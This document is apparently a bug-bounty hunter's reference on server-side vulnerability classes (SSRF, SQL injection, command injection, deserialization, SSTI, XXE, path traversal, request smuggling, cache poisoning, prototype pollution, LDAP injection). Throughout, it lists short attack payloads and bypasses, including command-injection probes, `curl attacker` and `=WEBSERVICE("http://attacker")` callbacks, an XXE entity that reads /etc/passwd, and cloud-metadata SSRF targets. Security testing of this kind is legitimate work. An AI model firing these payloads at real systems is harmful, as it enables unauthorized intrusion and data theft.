# SERVER-SIDE IDEA PACK — RCE / SSRF / SQLi / file ops / smuggling / pollution

> Assembled 2026-11-25 from: memory/targets server-side checklists (13 files),
> skills2 hunting-ideas bank (42 server-side weakness files = real disclosed
> reports), web2-vuln-classes (26-class reference), security-arsenal payloads,
> VECTOR_BANK, ai-digest parser-differential vectors, writeups corpus
> (RCE 104 / SSRF 37 / SQLi 34 / LFI / XXE). Use with idea_matrix: surfaces
> auto-generate these; this pack is the deep-dive manual.

## Class 1 — SSRF (the highest-payout server-side bug)

**Injection points**: every URL-taking param (?url=, webhook targets, import/link-preview/PDF/HTML-to-image generators, file fetch, avatar-from-URL, integrations, SSO/oidc jwks/sector_identifier_uri, webhook callbacks).

Escalation ladder (impact order):
1. Cloud metadata `169.254.169.254/latest/meta-data/` (+ IMDSv2 header bypass attempts: `X-aws-ec2-metadata-token: TTL` flow), GCP `metadata.google.internal` (needs `Metadata-Flavor: Google`), Azure `169.254.169.254/metadata/instance?api-version=...` (+ `Metadata:true`)
2. Internal service fingerprinting: 127.0.0.1 ports, 169.254.169.254, app internals (`localhost:8080/actuator`, consul 8500, redis 6379 via gopher)
3. `gopher://` → Redis/SMTP/Postgres RCE chain (gopherus)
4. Blind OOB: Collaborator/OAST callback (DNS + HTTP) — MANDATORY for blind cases (OOB-or-it-didn't-happen)

**11 IP-format bypass techniques** (web2-vuln-classes): decimal/octal/hex/double-hex IP encodings, `0.0.0.0`, short-form `127.1`, IPv6 `[::1]`/`[0:0:0:0:0:ffff:127.0.0.1]`, DNS-rebinding (rebind.networks), redirect chains (small redirector → internal), URL-parser confusion (`http://1.1.1.1&@2.2.2.2`, `http://1.1.1.1#@2.2.2.2`), rare schemes, Unicode homograph, `localhost.` trailing-dot DNS, 302-hop open redirectors.

**FP traps**: metadata pages render 405 to GET; internal IPs returning instant-200 may be proxy honeypots; DNS pinning breaks rebinding on cloud LBs. Prove content, not status.

## Class 2 — SQLi (incl. blind)

- **Entry params**: sort=, id=, filter=, log=, export columns, batch payloads
- **NEW — batch-endpoint nesting** (wp-json/batch/v1 pattern): validation runs per-item shallowly; NEST a crafted payload inside the batch array — server-side worker validates differently → unauth blind SQLi. Probe every /batch, /v1/batch, ?bulk= endpoint.
- **Detection**: `'` → error; `SLEEP(5)`/`pg_sleep(5)`/`WAITFOR DELAY` → time; boolean pairs (`' AND 1=1` vs `AND 1=2`)
- **Union**: order+group by to count columns; second-order SQLi: inject in register/profile, fires when admin views the data
- **WAF bypass ladder**: inline comments `/**/`, URL-encode double, `+` concat, JSON-in-body (different parser), Content-Type switch, HPP (param[] duplication), scientific-notation numbers, `/*!50000SLEEP(5)*/` MySQL version-gated comments
- **ORM-raw hunt**: params feeding .extra()/.raw()/f-string queries (django lesson in tech_lessons)
- **NoSQL operators**: `?user[$ne]=`, `[$regex]=`, `$where` JS injection — probe JSON bodies + query strings both
- **FP traps**: SLEEP in the DB vs app-level delay; error pages that are WAF blocks (FP_DB f69c6729 pattern); second-order needs a VIEWER to trigger

## Class 3 — RCE family

### 3a. Command/OS injection
- Injection contexts: filename (PDF gen, "compress this"), export options, integrations passing args to shells, `--curl-options`-style CLI passthroughs (wcurl/aws-cdk pattern), node `--run --` positional leakage
- Payloads: `; id`, `$(id)`, backticks, `%0Anid%00` (header-injection into sendmail), newline-in-filename for archivers
- Blind confirmation: DNS/OOB, time-based (`; sleep 10`), file-write to webroot (`/tmp` → check exposed), out-of-band via `curl attacker`

### 3b. Deserialization
- Java: ysoserial gadgets (CommonsCollections, JRMP) on cookies/viewstate/JMX; PHP: phar:// stream + phpggc chains (Zend/Slim/WordPress plugins); Python: pickle in session/cache data; .NET: ViewState (machineKey), Json.NET `$types`; Ruby: Marshal in cookies
- Entry points: session cookies, viewstate, import files, API objects, cache keys, message queues
- Sign: base64 blobs with magic prefixes (rO0AB Java, O: PHP, 804 .NET viewstate /9j, pickle \x80)

### 3c. SSTI
- Probe matrix: `{{7*7}}` (Jinja2/Twig), `${7*7}` (Freemarker/Velocity), `<%= 7*7 %>` (ERB), `#{7*7}` (Ruby/Thymeleaf), `{7*7}` (Smarty/Nunjucks), `${{7*7}}`
- Surfaces: email templates, PDF/report generators, CMS preview, error pages, i18n strings, notification templating
- Escalate per engine: Jinja2 → `{{ ''.__class__.__mro__[1].__subclasses__() }}`; Freemarker → `Execute` utility class
- FP trap: math evaluation in the browser (client-side templating) — verify SERVER-side rendering of the result

### 3d. Code injection (eval-family)
- GraphQL filter args executing JS (Node servers — real disclosed pattern), expression-language injectors, formula engines (SpreadsheetML, Formula fields)
- Payload: `eval` probes per language; Node: `require('child_process').exec('id')` inside free-text filters

## Class 4 — File operations

- **Path traversal ladder**: `../` variants, encoded (%2e%2e%2f, %252e), double, absolute-path injection (`/etc/passwd` after host), `....//`, null byte (legacy), Windows `..\`, UNC `\\host\share`
- **LFI → RCE**: /proc/self/environ, log poisoning (access log USER-AGENT), php://filter chains (iconv chain = no upload needed), session files, SSH authorized_keys via traversal+upload
- **NEW — symlink / link-following race** (CWE-59): upload + archive-extract (tar) with symlinks → write outside; TOCTOU between validation and write. Craft tar with `../` symlink members
- **NEW — insecure temp file**: predictable temp names on export/import features → pre-create/swap (race)
- **Zip-slip**: archive members with `../` (EDDI lazy-classload pattern: write a .jar/.class same-name as lazily loaded)
- **Upload bypass ladder**: double ext, magic bytes (GIF89a + PHP), .htaccess/web.config upload, SVG→XSS/XXE, polyglot (JPEG+PHP), Content-Type switch, chunked filename truncation (255-byte window to keep .php)
- **CSV formula injection** (NEW, CWE-1236): export features → cells starting `=`, `+`, `-`, `@` → `=cmd|'/c calc'!A1` / `=WEBSERVICE("http://attacker")` — hits the ADMIN who opens the export. Include newline-prefix variants to survive sanitizers

## Class 5 — XXE

- Classic file-read: `<!ENTITY xxe SYSTEM "file:///etc/passwd">`
- Blind OOB: external DTD → HTTP/DNS callback (Collaborator), error-based exfil via local DTD
- Vectors: SVG upload, DOCX/XLSX/PPTX ([Content_Types].xml), PDF generators, SAML metadata, RSS/XML importers, SOAP, Android XML parsers
- Parameter-entity tricks for multiline file reads; `xinclude` in XML→DOM pipelines

## Class 6 — HTTP smuggling / desync

- CL.TE / TE.CL / TE.TE differential (smuggler.py methodology)
- **NEW vectors (2026 corpus)**: `Transfer-Encoding: chunked, chunked, gzip` through reusable proxy connections (curl guard bypass); HTTP/1.1→H2 redirect not resetting `upload_chunked` flag → queued forged request
- Client-side desync +0-RTT; H2.C downgrade; smuggling → cache poison → stored XSS chain
- Detection: timing differential on poison probes; then one-shot attack on a REAL victim queue
- FP trap: proxy-only behavior — replay through the same connection reuse path

## Class 7 — Cache poisoning/deception

- Unkeyed header discovery (Param Miner): X-Forwarded-Host, X-Forwarded-Scheme, X-Original-URL, Fastly-Client-IP...
- Web cache deception: `/settings.js`-style path normalization (Kettle 2024 technique) → victim's cached PII
- Cache-key normalization diffs between edge/origin; `;`-parameter stripping differences
- **Surface**: static-file delivery chains (Mozilla addons pattern: poison the homepage-referenced assets = site-wide DoS/XSS)

## Class 8 — Prototype pollution & parser differentials

- `__proto__`/`constructor.prototype` in JSON bodies, query-string bracket syntax, jQuery $.extend sinks
- Server-side: lodash merge/fill, express body-parsers (`?__proto__[x]=`), qs `allowPrototypes`
- Gadget → RCE/XSS: child_process env, EJS/Jade render opts
- **Parser differential** (digest vector): same field parsed twice (proxy vs app, two lib versions) — one path validates, other executes
- **Re-parse after sanitize** (digest vector): sanitized output re-parsed downstream → sanitizer bypass (Tutanota XSS→RCE pattern)

## Class 9 — Injection variants

- **LDAP**: CVE-2021-29156 OAuth-discovery pattern (`field=*)(uid=*))(|(uid=*`); AND/OR filter balancing
- **XPath**: `'] | //user[username='admin` sequences in XML-backed auth
- **LDAP/XPath blind**: boolean error differentials, char-by-char attribute extraction
- **Expression-language**: OGNL (Struts), SpEL (Spring), EL (Jakarta) — `%%{...}` / `${...}` probes on framework error surfaces
- **CSV/delimiter/whitespace neutralization** (weakness-bank classes): formula injection + delimiter confusion in exports/imports

## Class 10 — Resource exhaustion (DoS, needs careful framing)

- Unthrottled resource CREATION (CWE-770): bulk-create objects/exports/webhooks → disk/CPU exhaustion (frame as integrity/availability impact on shared infra)
- Regex ReDoS on input-validation fields
- Batch endpoints with unbounded item arrays (nested batch payloads — also the SQLi vector above)
- Decompression bombs (zip/gzip quines) on import/processing
- Program OOS rules usually gate pure-DoS: chain to integrity/financial impact or skip

## Class 11 — Cloud/K8s server-side (see also cloud-misconfig, kubernetes notes)

- K8s: anonymous API 6443, kubelet 10250 SPDY exec, etcd 2379, dashboard skip-login
- Metadata via SSRF (class 1), role assumption chains (cloud-iam-deep)
- Weak session secret keys (elections.k8s.io disclosed pattern — harvested in corpus)

## Resource map

| Class | Session skill | memory/targets | skills2 | hunting-ideas file |
|---|---|---|---|---|
| SSRF | hunt-ssrf | ssrf.md, cloud-misconfig.md | web2-vuln-classes (11 bypasses), security-arsenal SSRF payloads | SERVER_SIDE_REQUEST_FORGERY*.md |
| SQLi | hunt-sqli | sqli.md, nosqli.md | security-arsenal SQLi payloads, WAF bypass | SQL_INJECTION/BLIND_SQL_INJECTION |
| RCE | hunt-rce | rce.md, deserialization.md | security-arsenal XXE/paths | DESERIALIZATION/CODE/OS_COMMAND_INJECTION |
| Files | hunt-lfi, hunt-file-upload | lfi.md, file-upload.md | web2-vuln-classes file ops | PHP_LFI/REMOTE_FILE_INCLUSION/EXTERNAL_CONTROL_OF_FILE_NAME |
| XXE | hunt-xxe | (xxe targets note) | security-arsenal XXE payloads | — |
| Smuggling | hunt-http-smuggling | http-smuggling.md | — | HTTP_REQUEST_SMUGGLING.md |
| Cache | hunt-cache-poison | cache-poison.md | — | CACHE_POISONING.md |
| Pollution | hunt-nodejs | framework-nodejs.md | — | — |
| LDAP/XPath | hunt-ldap | ldap-injection.md | — | LDAP_INJECTION.md |
| DoS | — | — | — | UNCONTROLLED_RESOURCE_CONSUMPTION / ALLOCATION_OF_RESOURCES |

## FP traps (server-side global)

- Status-code-only "hits": every claim needs body/content proof (FP_DB discipline)
- WAF block pages disguised as app responses (.env 403 pattern f69c6729)
- Client-side template math ≠ SSTI
- Blind SSRF: OOB-or-it-didn't-happen; DNS-only callbacks can be resolver quirks — get HTTP
- DoS claims: OOS on most programs without integrity/financial chain
